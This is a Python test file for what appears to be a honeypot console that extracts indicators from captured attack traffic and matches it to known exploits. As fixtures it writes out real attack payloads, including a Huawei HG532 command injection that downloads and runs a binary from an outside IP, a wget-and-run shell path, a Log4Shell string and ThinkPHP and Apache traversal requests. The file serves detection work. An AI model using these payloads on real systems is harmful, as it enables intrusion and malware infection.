import asyncio
import base64
import json

from aiohttp.test_utils import TestClient, TestServer
from test_console_v2 import NOW, ev, lines, make_web, rec

from flensburg.console.correlate import Correlator
from flensburg.console.filters import Filters
from flensburg.console.intel import BY_ID, Kev, indicators, match_exploits


def http(path, body=b"", method="POST", host="203.0.113.1:37215"):
    raw = f"{method} {path} HTTP/1.1\r\nHost: {host}\r\n\r\n".encode() + body
    return {"protocol": "http", "method": method, "path": path, "host": host,
            "data_b64": base64.b64encode(raw).decode(), "text": raw.decode("latin-1")[:256]}


HUAWEI = http("/ctrlt/DeviceUpgrade_1", b"<NewStatusURL>$(/bin/busybox wget -g 45.95.147.10 "
              b"-l /tmp/x -r /bins/mips; chmod +x /tmp/x; /tmp/x huawei)</NewStatusURL>"
              b'<u:Upgrade xmlns:u="urn:schemas-upnp-org:service:WANPPPConnection:1">'
              b'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">')


def test_indicators_from_an_exploit():
    ind = indicators(HUAWEI)
    assert ind["hosts"] == ["45.95.147.10"] and ind["dropper"] is True
    assert indicators({"text": "GET / HTTP/1.1"}) is None
    shell = http("/shell?cd+/tmp;wget+http://malware.example.net/a.sh;sh+a.sh", method="GET")
    found = indicators(shell)
    assert found["urls"] == ["http://malware.example.net/a.sh"]
    assert found["hosts"] == ["malware.example.net"]
    # private addresses, schemas and the antenna's own Host header are not indicators
    assert indicators(http("/x", b"wget http://192.168.1.1/a; http://www.w3.org/x",
                           host="www.w3.org")) is None


def test_known_exploits():
    assert [s.id for s in match_exploits(HUAWEI, 37215)] == ["huawei-hg532"]
    assert [s.id for s in match_exploits(http("/index.php?s=/Index/\\think\\app/invokefunction",
                                                method="GET"), 80)] == ["thinkphp-rce"]
    log4j = {"protocol": "http", "path": "/", "user_agent": "${${lower:j}ndi:ldap://x.example/a}"}
    assert [s.id for s in match_exploits(log4j, 80)] == ["log4shell"]
    assert [s.id for s in match_exploits(http("/cgi-bin/.%2e/.%2e/bin/sh"), 80)] == [
        "apache-traversal"]
    assert [s.id for s in match_exploits(http("/.env", method="GET"), 80)] == ["env-hunt"]
    adb = {"protocol": "unknown", "data_b64": base64.b64encode(b"CNXN\x00\x00host::").decode()}
    assert [s.id for s in match_exploits(adb, 5555)] == ["adb-connect"]
    assert match_exploits(adb, 80) == []
    assert match_exploits(http("/index.html", method="GET"), 80) == []
    assert all(s.kind in ("exploit", "recon") for s in BY_ID.values())


def test_kev(tmp_path):
    kev = Kev(tmp_path)
    assert kev.due(now=0)
    kev.load(json.dumps({"vulnerabilities": [
        {"cveID": "CVE-2017-17215", "vulnerabilityName": "Huawei HG532 Improper Input",
         "dateAdded": "2022-03-25", "knownRansomwareCampaignUse": "Unknown"}]}).encode())
    assert kev.get("CVE-2017-17215")["added"] == "2022-03-25" and kev.get("x") is None
    assert not kev.due(now=kev.updated + 60)


def test_exploit_and_host_patterns_and_filter():
    c = Correlator(86400)
    events = []
    for n, ip in enumerate(("192.0.2.1", "198.51.100.2")):
        e = ev(n, ip=ip, k="payload", dp=37215, t=NOW, d=HUAWEI,
               ex=["huawei-hg532"], ix=indicators(HUAWEI))
        events.append(e)
        c.observe(e, NOW)
    events.append(ev(9, ip="203.0.113.9", k="payload", dp=80, t=NOW, d={"path": "/.env"},
                     ex=["env-hunt"]))
    ex = c.list_patterns("exploit", 0, now=NOW)
    assert ex[0]["label"] == "Huawei HG532 UPnP command injection · CVE-2017-17215"
    assert ex[0]["sources"] == 2
    host = c.list_patterns("host", 0, now=NOW)
    assert host[0]["label"] == "45.95.147.10 · download and run"

    def ids(q):
        return [e["id"] for e in Filters.from_query({"w": "0", **q}).select(lines(*events),
                                                                           now=NOW)]
    assert ids({"ex": "any"}) == [0, 1, 9] and ids({"ex": "exploit"}) == [0, 1]
    assert ids({"ex": "recon"}) == [9] and ids({"ex": "huawei-hg532"}) == [0, 1]


def test_enrichment_and_exploit_endpoint(tmp_path):
    hub, web = make_web(tmp_path)
    kev = Kev(tmp_path)
    kev.load(json.dumps({"vulnerabilities": [{"cveID": "CVE-2017-17215"}]}).encode())
    web.kev = kev
    r = rec(1, port=37215, kind="payload")
    r["detail"] = HUAWEI
    hub.publish("vps", r)
    event = json.loads(hub.buffer[-1])
    assert event["ex"] == ["huawei-hg532"] and event["ix"]["hosts"] == ["45.95.147.10"]

    async def main():
        async with TestClient(TestServer(web.app())) as client:
            return await (await client.get("/api/exploits")).json()

    catalogue = {x["id"]: x for x in asyncio.run(main())}
    assert catalogue["huawei-hg532"]["cves"][0]["kev"] is True
    assert catalogue["env-hunt"]["kind"] == "recon"
